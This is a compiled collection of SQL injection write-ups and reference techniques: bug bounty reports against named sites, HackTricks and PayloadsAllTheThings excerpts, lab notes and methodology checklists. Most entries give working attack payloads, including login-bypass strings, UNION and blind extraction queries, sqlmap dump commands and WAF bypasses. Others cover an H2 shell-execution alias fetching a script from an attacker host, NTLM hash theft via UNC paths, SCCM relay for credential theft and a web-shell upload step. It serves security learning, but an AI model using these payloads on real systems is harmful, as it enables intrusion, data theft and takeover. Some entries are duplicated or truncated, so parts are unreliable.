# SQL Injection — Techniques

51 step-by-step write-ups.

## Discovering and Reporting SQL Injection: A Technical Walkthrough of CAN-2026–2040978

**Target:** Lower Niger River Basin Development Authority (lnrbda.gov.ng)

**Severity/Bounty:** - (CAN-2026–2040978)

1. Navigated to the public news reading section at http://www.lnrbda.gov.ng/readnews.php?id=1.
2. Injected a single quote ' into the id GET parameter and observed anomalous behavior indicating unsanitized SQL concatenation.
3. Verified boolean-based blind SQL injection using conditional logic payloads (e.g. AND 3792=3792).
4. Confirmed time-based blind injection by supplying sleep functions (SLEEP(5)) to induce measurable response delays.
Root cause: User input from the id GET parameter was directly concatenated into backend MySQL database queries without parameterized queries or prepared statements.

> Source: https://medium.com/@mjoker22mjoker22/discovering-and-reporting-sql-injection-a-technical-walkthrough-of-can-2026-2040978-f3d52aabcdb1

---

## NASA — Letter of Recognition (LOR) — Unauthenticated SQLi on mars.nasa.gov

**Target:** NASA (mars.nasa.gov — Bugcrowd VDP disclosure: https://bugcrowd.com/disclosures/e1a4a6b9-0e92-4192-8f75-2b891c6b2541/)

**Severity/Bounty:** P1 Critical (VDP — Letter of Recognition)

1. Identify the API endpoint: /api/v1/news_items/events/missions on mars.nasa.gov with an "order" parameter.
2. Test the order parameter for SQL injection — the WAF blocks most other endpoints on the domain, but this one was missed.
3. Confirm unauthenticated SQL injection: no credentials required, injectable directly from the internet.
4. Submit report via Bugcrowd; finding confirmed as P1-Critical (valid, not duplicate).
Root cause: The order parameter on the mars.nasa.gov API endpoint was not parameterized/sanitized; the WAF protecting other endpoints on the same domain did not cover this specific parameter, leaving an unauthenticated SQL injection exposed.

> Source: https://medium.com/@jockky.dev/nasa-letter-of-recognition-lor-e577ffb160b5

---

## How a Base64 Pic Parameter Led to SQL Injection (Boolean + UNION Confirmed)

**Target:** Undisclosed web application (HackerOne — bug bounty)

1. Identify ?pic= parameter that accepts a Base64-encoded value — normal values return page content.
2. Base64-encode a single quote: a'b → YSdi — submit ?pic=YSdi — response: HTTP 200 SIZE 0 (empty page). Base64-encode two quotes: a''b → YScnYg== — response: normal page. Odd quotes break syntax, even quotes restore it — classic SQL injection signature.
3. Confirm boolean control: encode ' OR 1=1 -- - → JyBPUiAxPTEtLSAt — response includes all rows concatenated in the .desc element.
4. Test UNION injection: ' UNION SELECT 1 -- works (one column); ' UNION SELECT 1,2 -- returns size 0 (SQL error) — confirms exactly one column in the query.
5. Extract database schema via UNION SELECT targeting information_schema; retrieve table names, column names, and data.
Root cause: Application decoded the Base64 pic parameter and interpolated the result directly into a SQL query without parameterization; Base64 encoding was not a security control and provided no protection against SQL injection once decoded.

> Source: https://medium.com/@laftman/%EF%B8%8F-%EF%B8%8F-how-a-base64-pic-225ebb0eba67

---

## Breaking the Silence — Blind SQL Injection, WAF Bypass, and SQLite

**Target:** Undisclosed application (bug bounty)

1. Identify a "category" filter parameter with two distinct responses: category=sales → "Records found"; category=test → "No records match" — boolean oracle confirmed.
2. Classic injection fails: sales' AND '1'='1 → "No records match" (both true and false conditions return same result — looks parameterized).
3. WAF bypass via string concatenation (SQLite syntax): sal'||'es → "Records found" — confirms SQLite string concatenation and injection.
4. Confirm backend is Node.js (category[$ne]=x parses to [object Object] — NoSQL operator hint); confirm SQLite via SQLite-specific functions.
5. Build boolean payload using SQLite functions: sales' AND SUBSTR(sqlite_version(),1,1)='3'-- → "Records found" vs "No records match" — extract version/data one character at a time.
Root cause: SQLite string concatenation operator (||) was not blocked by WAF (which only filtered classic SQL keywords/patterns); parameterization incorrectly assumed to be in place; boolean oracle enabled blind extraction.

> Source: https://medium.com/@neel.chauhan09/breaking-the-silence-blind-sql-injection-waf-bypass-and-sqlite-f7ddf7c02426

---

## Get Permissions

**Target:** N/A (reference: HACKTRICKS)

1. **Securable:** Defined as the resources managed by SQL Server for access control. These are categorized into:
   - **Server** – Examples include databases, logins, endpoints, availability groups, and server roles.
   - **Database** – Examples cover database role, application roles, schema, certificates, full text catalogs, and users.
   - **Schema** – Includes tables, views, procedures, functions, synonyms, etc.
2. **Permission:** Associated with SQL Server securables, permissions such as ALTER, CONTROL, and CREATE can be granted to a principal. Management of permissions occurs at two levels:
   - **Server Level** using logins
   - **Database Level** using users
3. **Principal:** This term refers to the entity that is granted permission to a securable. Principals mainly include logins and database users. The control over access to securables is exercised through the granting or denying of permissions or by including logins and users in roles equipped with access rights.

```sql
-- Show all securable classes
SELECT distinct class_desc FROM sys.fn_builtin_permissions(DEFAULT);
-- Show all built-in permissions
SELECT * FROM sys.fn_builtin_permissions(DEFAULT);
-- Get my permissions over the SERVER securable
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
-- Get my permissions over a database
USE <database>
SELECT * FROM fn_my_permissions(NULL, 'DATABASE');
-- Get members of the sysadmin role
Use master
EXEC sp_helpsrvrolemember 'sysadmin';
-- Check whether the current login is sysadmin
SELECT IS_SRVROLEMEMBER('sysadmin');
-- Show explicit permissions recorded for xp_cmdshell
Use master
EXEC sp_helprotect 'xp_cmdshell'
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Extracting passwords from SQL Server Linked Servers

**Target:** N/A (reference: HACKTRICKS)

An attacker can extract SQL Server Linked Servers passwords from the SQL Instances and get them in clear text, granting the attacker passwords that can be used to acquire a greater foothold on the target. The script to extract and decrypt the passwords stored for the Linked Servers can be found [here](https://www.richardswinbank.net/admin/extract_linked_server_passwords)

Some requirements, and configurations must be done in order for this exploit to work. First of all, you must have Administrator rights on the machine, or the ability to manage the SQL Server Configurations.

After validating your permissions, you need to configure three things, which are the following:

1. Enable TCP/IP on the SQL Server instances;
2. Add a Start Up parameter, in this case, a trace flag will be added, which is -T7806.
3. Enable remote admin connection.

To automate these configurations, [this repository ](https://github.com/IamLeandrooooo/SQLServerLinkedServersPasswords/)has the needed scripts. Besides having a powershell script for each step of the configuration, the repository also has a full script which combines the configuration scripts and the extraction and decryption of the passwords.

For further information, refer to the following links regarding this attack: [Decrypting MSSQL Database Link Server Passwords](https://www.netspi.com/blog/technical/adversary-simulation/decrypting-mssql-database-link-server-passwords/)

[Troubleshooting the SQL Server Dedicated Administrator Connection](https://www.mssqltips.com/sqlservertip/5364/troubleshooting-the-sql-server-dedicated-administrator-connection/)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## C2 over embedding traffic

**Target:** N/A (reference: HACKTRICKS)

1. check in with `AI_GENERATE_EMBEDDINGS(N'checkin' USE MODEL <model>)`
2. parse tasking with `OPENJSON`
3. execute OS commands with `xp_cmdshell` **or** directly via CLR / `CreateProcessW`
4. send command output back in another embedding request
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## From NetNTLMv2 capture to MSSQL silver ticket (PAC group injection)

**Target:** N/A (reference: HACKTRICKS)

1. Capture the SQL Server service account NetNTLMv2 via `xp_dirtree '\\\\<attacker_ip>\\share'` with Responder (Hashcat mode 5600 to crack).
2. Derive the service NTLM hash from the recovered password:
3. Get the domain SID bytes with `SELECT SUSER_SID('DOMAIN\\Domain Users');` (RID = last 4 bytes, little endian). Map/brute RIDs with `nxc mssql ... --rid-brute` to find a group granting sysadmin (e.g., RID `1105`).
4. Forge a silver ticket for the MSSQL SPN with the privileged group RID injected in the PAC:
5. Enable `xp_cmdshell` if needed; commands run as the SQL Server service account even when impersonating via the forged ticket.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## H2 JDBC URL / connection-pool injection

**Target:** N/A (reference: HACKTRICKS)

If an application lets you edit an **H2 JDBC URL** (for example through a DB connection-pool config page), treat it as a potential code-execution surface. H2 can run SQL automatically when a connection opens using `INIT=`, and `RUNSCRIPT` can pull that SQL from an attacker-controlled URL. In Apache NiFi this was exposed as **CVE-2023-34468** in `DBCPConnectionPool` / `HikariCPConnectionPool` through **1.21.0**; **1.22.0** rejects H2 JDBC URLs for that vulnerable surface.

Typical workflow:

1. Change the URL to something like `jdbc:h2:mem:maint;INIT=RUNSCRIPT FROM 'http://ATTACKER/poc.sql'`.
2. Force the target to open a **new** connection (disable/re-enable the pool, restart the dependent job, or trigger reconnection another way).
3. Serve `poc.sql` from a simple HTTP server and watch the access logs to confirm the trigger. Stop scheduled tasks while iterating payloads because some apps will reconnect and fetch the script repeatedly.

A common second stage is to register a Java-backed function with `CREATE ALIAS` and turn SQL execution into OS command execution:

```sql
CREATE ALIAS SHELLEXEC AS $$
String shellexec(String cmd) throws java.io.IOException {
  String[] c = {"bash", "-c", cmd};
  java.util.Scanner s = new java.util.Scanner(
    Runtime.getRuntime().exec(c).getInputStream()
  ).useDelimiter("\A");
  return s.hasNext() ? s.next() : "";
} $$;
CALL SHELLEXEC('id');
```

Using `bash -c` keeps redirections, pipes, and `&` working for reverse-shell payloads; without a shell wrapper, `Runtime.getRuntime().exec(...)` does not interpret those metacharacters for you.

**NiFi note:** before spending time on the H2 path, check whether the user can create or schedule processors such as `ExecuteProcess`. In NiFi, that level of flow administration is already equivalent to OS command execution even without the H2-specific bug.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Remote Database Access & NTLM Credential Theft (2023)

**Target:** N/A (reference: HACKTRICKS)

Since Jet 4.0 every query can reference a table located in a *different* `.mdb/.accdb` file via the `IN '<path>'` clause:

```sql
SELECT first_name FROM Employees IN '\\server\share\hr.accdb';
```

If user input is concatenated into the part after **IN** (or into a `JOIN … IN` / `OPENROWSET` / `OPENDATASOURCE` call) an attacker can specify a **UNC path** that points to a host they control. The engine will:

1. try to authenticate over SMB / HTTP to open the remote database; 
2. leak the web-server’s **NTLM credentials** (forced authentication); 
3. parse the remote file – a malformed or malicious database can trigger Jet/ACE memory-corruption bugs that have been patched multiple times (e.g. CVE-2021-28455).

Practical injection example:

```sql
1' UNION SELECT TOP 1 name
   FROM MSysObjects
   IN '\\attacker\share\poc.mdb'-- -
```

Impact:

* Out-of-band exfiltration of Net-NTLMv2 hashes (usable for relay or offline cracking).
* Potential remote code execution if a new Jet/ACE parser bug is exploited.

Mitigations (recommended even for legacy Classic ASP apps):

* Add the registry value `AllowQueryRemoteTables = 0` under `HKLM\Software\Microsoft\Jet\4.0\Engines` (and under the equivalent ACE path). This forces Jet/ACE to reject remote paths starting with `\\`.
* Block outbound SMB/WebDAV at the network boundary.
* Sanitize / parameterise any part of a query that may end up inside an `IN` clause.

The forced-authentication vector was revisited by Check Point Research in 2023, proving it is still exploitable on fully patched Windows Server when the registry key is absent.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## MySQL Full-Text Search (FTS) BOOLEAN MODE operator abuse (WOR)

**Target:** N/A (reference: HACKTRICKS)

This is not a classic SQL injection. When developers pass user input into `MATCH(col) AGAINST('...' IN BOOLEAN MODE)`, MySQL executes a rich set of Boolean search operators inside the quoted string. Many WAF/SAST rules only focus on quote breaking and miss this surface.

Key points:
- Operators are evaluated inside the quotes: `+` (must include), `-` (must not include), `*` (trailing wildcard), `"..."` (exact phrase), `()` (grouping), `<`/`>`/`~` (weights). See MySQL docs.
- This allows presence/absence and prefix tests without breaking out of the string literal, e.g. `AGAINST('+admin*' IN BOOLEAN MODE)` to check for any term starting with `admin`.
- Useful to build oracles such as “does any row contain a term with prefix X?” and to enumerate hidden strings via prefix expansion.

Example query built by the backend:

```sql
SELECT tid, firstpost
FROM threads
WHERE MATCH(subject) AGAINST('+jack*' IN BOOLEAN MODE);
```

If the application returns different responses depending on whether the result set is empty (e.g., redirect vs. error message), that behavior becomes a Boolean oracle that can be used to enumerate private data such as hidden/deleted titles.

Sanitizer bypass patterns (generic):
- Boundary-trim preserving wildcard: if the backend trims 1–2 trailing characters per word via a regex like `(\b.{1,2})(\s)|(\b.{1,2}$)`, submit `prefix*ZZ`. The cleaner trims the `ZZ` but leaves the `*`, so `prefix*` survives.
- Early-break stripping: if the code strips operators per word but stops processing when it finds any token with length ≥ min length, send two tokens: the first is a junk token that meets the length threshold, the second carries the operator payload. For example: `&&&&& +jack*ZZ` → after cleaning: `+&&&&& +jack*`.

Payload template (URL-encoded):

```
keywords=%26%26%26%26%26+%2B{FUZZ}*xD
```

- `%26` is `&`, `%2B` is `+`. The trailing `xD` (or any two letters) is trimmed by the cleaner, preserving `{FUZZ}*`.
- Treat a redirect as “match” and an error page as “no match”. Don’t auto-follow redirects to keep the oracle observable.

Enumeration workflow:
1) Start with `{FUZZ} = a…z,0…9` to find first-letter matches via `+a*`, `+b*`, …
2) For each positive prefix, branch: `a* → aa* / ab* / …`. Repeat to recover the whole string.
3) Distribute requests (proxies, multiple accounts) if the app enforces flood control.

Why titles often leak while contents don’t:
- Some apps apply visibility checks only after a preliminary MATCH on titles/subjects. If control-flow depends on the “any results?” outcome before filtering, existence leaks occur.

Mitigations:
- If you don’t need Boolean logic, use `IN NATURAL LANGUAGE MODE` or treat user input as a literal (escape/quote disables operators in other modes).
- If Boolean mode is required, strip or neutralize all Boolean operators (`+ - * " ( ) < > ~`) for every token (no early breaks) after tokenization.
- Apply visibility/authorization filters before MATCH, or unify responses (constant timing/status) when the result set is empty vs. non-empty.
- Review analogous features in other DBMS: PostgreSQL `to_tsquery`/`websearch_to_tsquery`, SQL Server/Oracle/Db2 `CONTAINS` also parse operators inside quoted arguments.

Notes:
- Prepared statements do not protect against semantic abuse of `REGEXP` or search operators. An input like `.*` remains a permissive regex even inside a quoted `REGEXP '.*'`. Use allow-lists or explicit guards.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## When the storage response redirects to the sink

**Target:** N/A (reference: HACKTRICKS)

1. Create an account with the SQLi payload inside the "email" field
2. Logout
3. Login with that account (login.txt)
4. Send a request to execute the SQL injection (second.txt)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Detection & Hardening

**Target:** N/A (reference: HACKTRICKS)

1. **Monitor MP logins** – any MP computer account logging in from an IP that isn’t its host ≈ relay.
2. Enable **Extended Protection for Authentication (EPA)** on the site database (`PREVENT-14`).
3. Disable unused NTLM, enforce SMB signing, restrict RPC (
   same mitigations used against `PetitPotam`/`PrinterBug`).
4. Harden MP ↔ DB communication with IPSec / mutual-TLS.
5. **Constrain PXE exposure** – firewall UDP/4011 and TFTP to trusted VLANs, require PXE passwords, and alert on TFTP downloads of `SMSBoot\\*\\pxe\\variables.dat`.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## TL;DR

**Target:** N/A (reference: HACKTRICKS)

By coercing a **System Center Configuration Manager (SCCM) Management Point (MP)** to authenticate over SMB/RPC and **relaying** that NTLM machine account to the **site database (MSSQL)** you obtain `smsdbrole_MP` / `smsdbrole_MPUserSvc` rights.  These roles let you call a set of stored procedures that expose **Operating System Deployment (OSD)** policy blobs (Network Access Account credentials, Task-Sequence variables, etc.).  The blobs are hex-encoded/encrypted but can be decoded and decrypted with **PXEthief**, yielding plaintext secrets.

High-level chain:
1. Discover MP & site DB ↦ unauthenticated HTTP endpoint `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Start `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Coerce MP using **PetitPotam**, PrinterBug, DFSCoerce, etc.
4. Through the SOCKS proxy connect with `mssqlclient.py -windows-auth` as the relayed **<DOMAIN>\\<MP-host>$** account.
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (or `MP_GetPolicyBodyAfterAuthorization`)
6. Strip `0xFFFE` BOM, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Secrets such as `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password`, etc. are recovered without touching PXE or clients.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Lab randomizes table and column names per instance identifie

**Target:** N/A (reference: LEARNED)

previous solve fails. Discover identifiers at runtime.

OBSERVED instance identifiers:
  table:    users_ywjwmr
  columns:  username_fgqhco, password_jovlhc, email
(public schema also had "products".)

Chain that worked, PostgreSQL:
  1. ' ORDER BY 1 / 2 -> 200, ORDER BY 3+ -> 500. 2 columns.
  2. ' UNION SELECT 'X','Y'--  -> both rendered, arity and visibility confirmed.
  3. Table name:
     ' UNION SELECT table_schema||'.'||table_name, table_type
       FROM information_schema.tables WHERE table_schema='public'--
     -> 2 rows: users_ywjwmr (BASE TABLE), products (BASE TABLE)
     UNFILTERED the same query returned 179 rows of pg_catalog / information_schema noise.
  4. Column names:
     ' UNION SELECT column_name, data_type FROM information_schema.columns
       WHERE table_name='users_ywjwmr' AND table_schema='public'--
     -> email / character varying, password_jovlhc / character varying, username_fgqhco / character varying
  5. Dump, one credential per rendered row (concatenating into one column reads better):
     ' UNION SELECT username_fgqhco||' :: '||password_jovlhc, 'x' FROM users_ywjwmr--
     -> carlos :: uboqa51lqzla6qhnt0ie
        wiener :: q7mvtfwbz6iajrl4ujpv
        administrator :: 3ijs7bq3itv3ezd6d558
  6. Logged in as administrator with the extracted password -> lab Solved.
Root cause: N/A (reference technique, no target context)

---

## sqlmap -r request.txt --risk 3 --level 5 --tamper=space2comment --random-agent

**Target:** N/A (reference: NOTES)

to call on stored data?

There exist some SQLi polyglots, i.e (Mathias Karlsson);
SLEEP(1) /*‘ or SLEEP(1) or ‘“ or SLEEP(1) or “*/

‘%2Bbenchmark(3200,SHA1(1))%2B’
‘+BENCHMARK(40000000,SHA1(1337))+’

' or ''-'
" or ""-"
" or true--
' or true--
admin' --
admin' #
admin'/*
admin' or '1'='1
admin' or '1'='1'--
admin' or '1'='1'#
admin'or 1=1 or ''='
admin' or 1=1
admin' or 1=1--
admin' or 1=1#
admin' or 1=1/*

Reports:-
Bypassing Cloudflare’s SQL Injection Filter
https://medium.com/@amitdutta6026/bypassing-cloudflares-sql-injection-filter-without-origin-ip-discovery-2bb8c97bc5db

Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data --SQLMAP
1. Use Burp Suite to intercept and modify the request that sets the product category filter.
2. Modify the category parameter, giving it the value 'or 1=1--
3. Submit the request, and verify that the response now contains one or more unreleased products.

Lab: SQL injection vulnerability allowing login bypass
1. Use Burp Suite to intercept and modify the login request. 
2. Modify the username parameter, giving it the value: administrator'--
Root cause: N/A (reference technique, no target context)

---

## sqlmap -r request.txt --risk 3 --level 5 --tamper=space2comment --random-agent

**Target:** N/A (reference: NOTES)

products.

Lab: SQL injection vulnerability allowing login bypass
1. Use Burp Suite to intercept and modify the login request. 
2. Modify the username parameter, giving it the value: administrator'--

Lab: SQL injection attack, querying the database type and version on Oracle --SQLMAP
1. Use Burp Suite to intercept and modify the request that sets the product category filter.
2. Determine the number of columns that are being returned by the query and which columns contain text data. Verify that the query is returning two columns, both of which contain text, using a payload like the following in the category parameter:
' union select 'abcde','sdfalsdhfaksdf' from dual--
3. Use the following payload to display the database version:  ' union select banner, null from v$version--

Lab: SQL injection attack, querying the database type and version on MySQL and Microsoft --SQLMAP
1. Use Burp Suite to intercept and modify the request that sets the product category filter.
2. Determine the number of columns that are being returned by the query and which columns contain text data. Verify that the query is returning two columns, both of which contain text, using a payload like the following in the category parameter:
'union select 'abc','def'#
3. Use the following payload to display the database version: 'union select @@version, null#
Root cause: N/A (reference technique, no target context)

---

## MSSQL Union Based

**Target:** N/A (reference: PATT)

1. Extract databases names
2. Extract tables from Injection database
3. Extract columns for the table Users
4. Finally extract the data
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Second Order SQL Injection

**Target:** N/A (reference: PATT)

Second Order SQL Injection is a subtype of SQL injection where the malicious SQL payload is primarily stored in the application's database and later executed by a different functionality of the same application.
Unlike first-order SQLi, the injection doesn't happen right away. It is **triggered in a separate step**, often in a different part of the application.

1. User submits input that is stored (e.g., during registration or profile update).

   ```text
   Username: attacker'--
   Email: attacker@example.com
   ```

2. That input is saved **without validation** but doesn't trigger a SQL injection.

   ```sql
   INSERT INTO users (username, email) VALUES ('attacker\'--', 'attacker@example.com');
   ```

3. Later, the application retrieves and uses the stored data in a SQL query.

   ```python
   query = "SELECT * FROM logs WHERE username = '" + user_from_db + "'"
   ```

4. If this query is built unsafely, the injection is triggered.
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Lab randomizes table and column names per instance — identifier discovery is mandatory, payloads are not porta

**Target:** N/A (reference: own notes)

METHOD: On this lab the users table and its credential columns carry fresh random suffixes per instance. Any payload memorised from a writeup or a previous solve fails. Discover identifiers at runtime.

OBSERVED instance identifiers:
  table:    users_ywjwmr
  columns:  username_fgqhco, password_jovlhc, email
(public schema also had "products".)

Chain that worked, PostgreSQL:
  1. ' ORDER BY 1 / 2 -> 200, ORDER BY 3+ -> 500. 2 columns.
  2. ' UNION SELECT 'X','Y'--  -> both rendered, arity and visibility confirmed.
  3. Table name:
     ' UNION SELECT table_schema||'.'||table_name, table_type
       FROM information_schema.tables WHERE table_schema='public'--
     -> 2 rows: users_ywjwmr (BASE TABLE), products (BASE TABLE)
     UNFILTERED the same query returned 179 rows of pg_catalog / information_schema noise.
  4. Column names:
     ' UNION SELECT column_name, data_type FROM information_schema.columns
       WHERE table_name='users_ywjwmr' AND table_schema='public'--
     -> email / character varying, password_jovlhc / character varying, username_fgqhco / character varying
  5. Dump, one credential per rendered row (concatenating into one column reads better):
     ' UNION SELECT username_fgqhco||' :: '||password_jovlhc, 'x' FROM users_ywjwmr--
     -> carlos :: uboqa51lqzla6qhnt0ie
        wiener :: q7mvtfwbz6iajrl4ujpv
        administrator :: 3ijs7bq3itv3ezd6d558
  6. Logged in as administrator with the extracted password -> lab Solved.

ENGINE NOTES: PostgreSQL. sys.objects 500s (SQL Server only). pg_tables and information_schema both work. version() works. There is no FROM dual requirement on PostgreSQL.

TRANSFERABLE LESSON: on targets with non-deterministic identifiers, the reusable asset is the DISCOVERY CHAIN, not the payload. Structure the method around information_schema queries that derive names at runtime.

TIER: hypothesis. Lab-only.
Root cause: N/A (reference technique, no target context)

---

## SQL Injection — Union-based

**Target:** N/A (reference: personal security KB)

1. Identify injection point (GET/POST param, header, cookie)
2. Confirm injection with ' or '-- or 1=1
3. Determine number of columns via ORDER BY n or UNION SELECT NULL
4. Identify string-compatible columns
5. Enumerate database: version, tables, columns
6. Extract target data
7. Save POST request to req.txt and run: sqlmap -r req.txt

Root cause: N/A (reference technique, no target context)

---

## SQL Injection — Blind Boolean-based

**Target:** N/A (reference: personal security KB)

1. Identify injection point
2. Establish true vs false response difference
3. Use SUBSTRING/SUBSTR to extract data char by char
4. Automate with sqlmap --technique=B or custom python script

Root cause: N/A (reference technique, no target context)

---

## Methodology

**Target:** N/A (reference: personal KB)

1. Identify injection points: parameters, headers, cookies, JSON fields
2. Test for errors with `'`, `"`, `;`
3. Confirm with tautologies (`or 1=1`) and false conditions (`and 1=2`)
4. Identify DBMS from error messages or DBMS-specific functions
5. Determine injection type: UNION, error, blind boolean, time, OOB
6. For UNION: find column count via ORDER BY / UNION SELECT nulls
7. Extract schema via `information_schema` or DBMS-specific tables
8. Check for stacked queries, second-order injection, PDO quirks
9. Test WAF bypasses: encoding, case, whitespace substitution

Root cause: N/A (reference technique, no target context)

---

## Union-Based SQL Injection in a HackerOne Public VDP (Path Segment, No Named Parameter)

**Target:** HackerOne public VDP program (domain redacted as example.com)

**Severity/Bounty:** - (accepted by program)

1. Recon the target with waybackurls, GitHub recon and Google dorking, then browse the site through Burp and test every URL for XSS/SQLi.
2. Append a single quote ' to URLs, including path segments that have no query parameter (e.g. /used-vehicles/example--resale-BB005809R').
3. A 500 response on a path segment shows the value is concatenated into a SQL query; balance the query with ' -- - and confirm the page returns normally.
4. Find the column count with ORDER BY n -- -, incrementing n until the response breaks (40 columns here).
5. Inject UNION SELECT 1..40 and locate the reflected column; since there is no id parameter to set negative, append .%25 (URL-encoded %) to force the original query to return zero rows.
6. Replace the reflected column with database(), user(), version() to extract data, then report.
Root cause: A path segment was concatenated into a SQL query without parameterisation, so quote injection in the URL path broke the query and enabled UNION-based extraction.

> Source: https://doordiefordream.medium.com/how-i-found-union-based-sql-injection-in-hackerone-public-vdp-program-7c76d61f6c77

---

## CVE-2024-36837 - Unauthenticated SQL Injection in CRMEB v5.2.2 (Bounty)

**Target:** CRMEB v5.2.2 (ProductController.php getProductList)

**Severity/Bounty:** High (bounty paid)

1. Fingerprint CRMEB instances (FOFA dork: title="CRMEB"); the vulnerable endpoint is /api/products.
2. Send GET /api/products?limit=20&priceOrder=&salesOrder=&selectId=GTID_SUBSET(CONCAT(0x7e,(SELECT+(ELT(3550=3550,md5(<random>)))),0x7e),3550).
3. Use a random integer and look for its MD5 hash plus "SQLSTATE" in an HTTP 200 application/json response - that confirms error/boolean-based injection.
4. Swap the injected expression for data-extraction queries (version(), database(), table/column dumps) through the same selectId parameter.
Root cause: The selectId parameter in ProductController.php getProductList is passed into a SQL expression (GTID_SUBSET) without validation, allowing unauthenticated error/boolean-based SQL injection.

> Source: https://osintteam.blog/sql-injection-vulnerability-in-crmeb-v-5-2-2-bounty-7bc056a19cce

---

## Time-Based SQL Injection via a JSON query Parameter ($500 x 4 = $2,000)

**Target:** CRM-type bug bounty program

**Severity/Bounty:** $2,000 (four $500 reports)

1. Scrape newly published programs and map the application in Burp.
2. Grep the JavaScript for DB terms (`sqlite`, `executeCommand`, `query`) and use Burp's global search to find requests whose body contains `query`.
3. Take the JSON body `{ query: "..." }` and inject `')+select+benchmark(1000000, md5('a'));# — `.
4. Measure the response delay and scale the benchmark value until the timing difference is unambiguous.
5. Repeat on every endpoint with the same `query` parameter; the author filed four separate reports and was paid $500 for each.
Root cause: A JSON query parameter was concatenated into a SQL statement executed server-side without parameterisation or allowlisting, giving arbitrary SQL execution.

> Source: https://medium.com/@nireshpandian19/sql-injections-and-the-cute-2000-bounty-2d18441ee0e3

---

## SQL Injection in a Job-Portal ID Parameter Exposes 1.1M Job Seekers' PII

**Target:** staterecruit.in (government job portal)

1. Apply for a job and reach the acknowledgement page; note that data is fetched by an `id` parameter with no visible API call.
2. Send the request to Burp/sqlmap and confirm injection with a boolean/time probe on `id`.
3. Run `sqlmap -u "https://staterecruit.in/...?id=1" --batch --dbs` (then `--dump`) to enumerate databases.
4. Dump the job-seeker tables (names, addresses, documents) — ~1.1 million records.
5. Report the injection with the minimal proof and the data volume.
Root cause: The `id` parameter was concatenated into a SQL query without parameterisation, allowing sqlmap to enumerate and dump the job-seeker database.

> Source: https://infosecwriteups.com/sql-injection-how-i-secured-personal-information-pii-of-1-1m-job-seekers-7f7c55d11fbc

---

## Blind SQL injection in a letter parameter found in five minutes

**Target:** Bug bounty target (redacted)

**Severity/Bounty:** Not stated

1. Append a quote to a parameter: `?letter=a'` returns "Query failed", so the input reaches the query.
2. Determine the column count: `ORDER BY 1` works, `ORDER BY 2` fails - one column.
3. `UNION SELECT VERSION()` executes but nothing is reflected, so switch to boolean blind.
4. Compare `a' AND 'omar'='omar` (large content-length) with `a' AND 'omar'='not-omar` (about 5k).
5. Extract data with `ORD(MID(VERSION(),1,1))>96` style predicates, one bit at a time.
Root cause: The parameter is concatenated into the SQL query with no parameterisation, and error/response differences leak the boolean result.

> Source: https://infosecwriteups.com/how-i-found-multiple-sql-injections-in-5-minutes-in-bug-bounty-40155964c498

---

## SQL injection in a government portal parameter

**Target:** cmcell.tn.gov.in (Tamil Nadu government)

**Severity/Bounty:** Not stated

1. Map the portal's POST forms and append a single quote to each parameter.
2. One parameter breaks the query and returns a database error, confirming injection.
3. Save the request and run `sqlmap -r req.txt --batch --dbs` to enumerate databases.
4. Extract the tables holding user data (the report stopped at proof of access).
Root cause: The parameter is concatenated into the SQL statement without parameterisation or escaping.

> Source: https://infosecwriteups.com/the-day-i-end-up-finding-that-critical-database-info-leaking-on-cm-cell-tn-application-b6c126687f13

---

## Error-based SQL injection with a WAF bypass on the login form

**Target:** Bug bounty target (redacted)

**Severity/Bounty:** Not stated

1. Put a quote in the `email` parameter: `email=qaramany'` - the response grows and the error points at line 4173 of a SQL file.
2. Confirm error-based injection, then find the WAF blocks default sqlmap traffic.
3. Bypass with tamper scripts (`--tamper=space2comment,between,randomcase`) plus a browser-like User-Agent and matching `Referer`.
4. Extract the database through the error channel.
Root cause: Input is concatenated into the query, and the WAF only filters known sqlmap signatures instead of fixing the injection.

> Source: https://c0nqr0r.medium.com/error-based-sql-injection-with-waf-bypass-manual-exploit-100-bab36b769005

---

## School portal: SQLi login bypass to admin, file-upload RCE and full data control

**Target:** School management portal (Bangladesh, redacted IP:port)

**Severity/Bounty:** Not stated

1. Find the student login portal on an IP:port and try `1'or'1'='1` in the username - you are logged in as a student without a password.
2. The URL is `.../Login?_lgn_ID=_stlgn`; change the value to `1` and the admin login page appears.
3. The same quote payload fails there; use `' or 1=1 -- -` to bypass the admin login.
4. As admin: read/add/modify/delete every student record (past and present), pay their monthly fees, and send SMS from the school's number.
5. Upload a web shell through the admin file upload for RCE and full site takeover.
Root cause: Every login query concatenates user input, and the admin/file-upload functions sit behind nothing more than that SQL query - one injection gives full administrative and code-level control.

> Source: https://ntf-sadnan.medium.com/how-i-hacked-my-crushs-school-c469539e3670

---

## Blind SQL injection on a DELETE request ($1,300)

**Target:** Bug bounty program (redacted)

**Severity/Bounty:** USD 1,300

1. Map the app's write operations; a delete action (`DELETE /api/.../<id>`) takes an identifier that is passed to the database.
2. Do not fuzz the delete endpoint - test each parameter by hand, one request at a time, with a time-based probe.
3. Confirm with `' AND (SELECT 8839 FROM (SELECT(SLEEP(5)))uzIY) AND 'mSUA'='mSUA` and check the response delay; repeat once to rule out latency.
4. Capture the working request into a file and run sqlmap `-r request.txt --level 5 --risk 3 --dbs` to enumerate databases.
5. Report the injection with the delay evidence and the extracted schema; paid $1,300.
